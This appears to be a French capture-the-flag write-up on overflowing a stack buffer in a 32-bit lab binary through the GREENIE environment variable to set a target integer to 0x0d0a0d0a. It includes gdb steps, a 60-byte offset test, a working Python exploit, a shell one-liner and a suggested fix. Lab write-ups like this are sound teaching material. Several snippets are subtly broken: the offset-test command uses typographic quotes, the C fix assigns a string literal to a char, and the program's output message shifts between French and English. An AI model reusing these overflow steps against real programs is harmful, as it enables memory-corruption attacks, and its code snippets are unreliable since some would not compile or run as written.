# ex02 – Exploitation d'un débordement de tampon de variable d'environnement

## Présentation
Ce défi consistait à exploiter un débordement de tampon via une **variable d'environnement** nommée `GREENIE` dans un binaire ELF 32 bits vulnérable.  
Le fichier binaire contient un appel de fonction classique non sécurisé qui copie la valeur de la variable d'environnement `GREENIE` dans un tampon de pile de taille fixe **sans vérifier la longueur**, ce qui nous permet de remplacer la mémoire adjacente, en particulier une valeur entière cible.

Objectif : **modifier une variable spécifique pour lui attribuer la valeur correcte** afin que le programme affiche :
```
vous avez correctement modifié la variable
```

---

## Solution étape par étape

### 1. Inspecter le fichier binaire
Nous vérifions le type de fichier binaire et recherchons les chaînes pertinentes :

```bash
file ./bin
strings -n 6 -t x ./bin | grep -i greenie
```

Le résultat affiché était le suivant :
```
5e0 GREENIE
5e8 please set the GREENIE environment variable
618 vous avez correctement modifié la variable
```
Cela a confirmé que `GREENIE` était bien lu par le programme.

---

### 2. Désassembler et localiser la valeur cible
À l'aide de `gdb` :
```bash
gdb ./bin
(gdb) disas main
```
Nous avons trouvé la comparaison critique :
```
0x080484e8 <main+84>: cmp $0xd0a0d0a, %eax
```
Signification : la valeur à un certain emplacement de la pile doit être **0x0d0a0d0a** (little-endian) pour réussir.

---

### 3. Déterminer le décalage
Nous avons testé les charges utiles pour trouver où le remplacement avait eu lieu.

Par exemple :
```bash
export GREENIE=$(python3 -c “print(« JUNK » + “A”*60 + « BBBB »)”)
./bin
```
Cela a affiché :
```
Try again, you got 0x42424242
```
Cela a confirmé que le **décalage 60** à partir du début de la charge utile a écrasé la cible.

---

### 4. Executer l'exploit
Charge utile fonctionnelle :
```python
import os, struct

p = b"JUNK" + b"A"*60 + struct.pack("<I", 0x0d0a0d0a)
os.environ["GREENIE"] = p.decode("latin1")
os.execv("./bin", ["./bin"])
```
Exécution :
```bash
python3 exploit.py
```
ou executer directement

```bash
GREENIE=`python -c "print 'A' * 64 + '\x0a\x0d\x0a\x0d'"` ./bin
```
Résultat :
```
you have correctly modified the variable
```

---

## Pourquoi cela fonctionne
Le programme vulnérable utilise `strcpy` (ou similaire) pour copier la variable d'environnement dans un tampon de pile de taille fixe sans vérifier la longueur. Le débordement écrase la mémoire **juste au-delà du tampon**, y compris la variable comparée à `0x0d0a0d0a`.

En ajoutant soigneusement 60 octets `A`, nous alignons l'écrasement exactement à l'endroit où la valeur cible est stockée.

---

## Correction suggérée
**Remplacez les fonctions non sécurisées telles que `strcpy` par des alternatives limitées** :
```c
strncpy(buffer, getenv(« GREENIE »), sizeof(buffer) - 1);
buffer[sizeof(buffer) - 1] = “\0”;
```
Ou utilisez des API modernes plus sûres (`strlcpy`, `snprintf`) pour empêcher l'écriture au-delà de la limite du tampon.

De plus :
- Validez la longueur des variables d'environnement avant de les copier.
- Utilisez des options de compilation telles que `-fstack-protector` et activez **ASLR**.

---
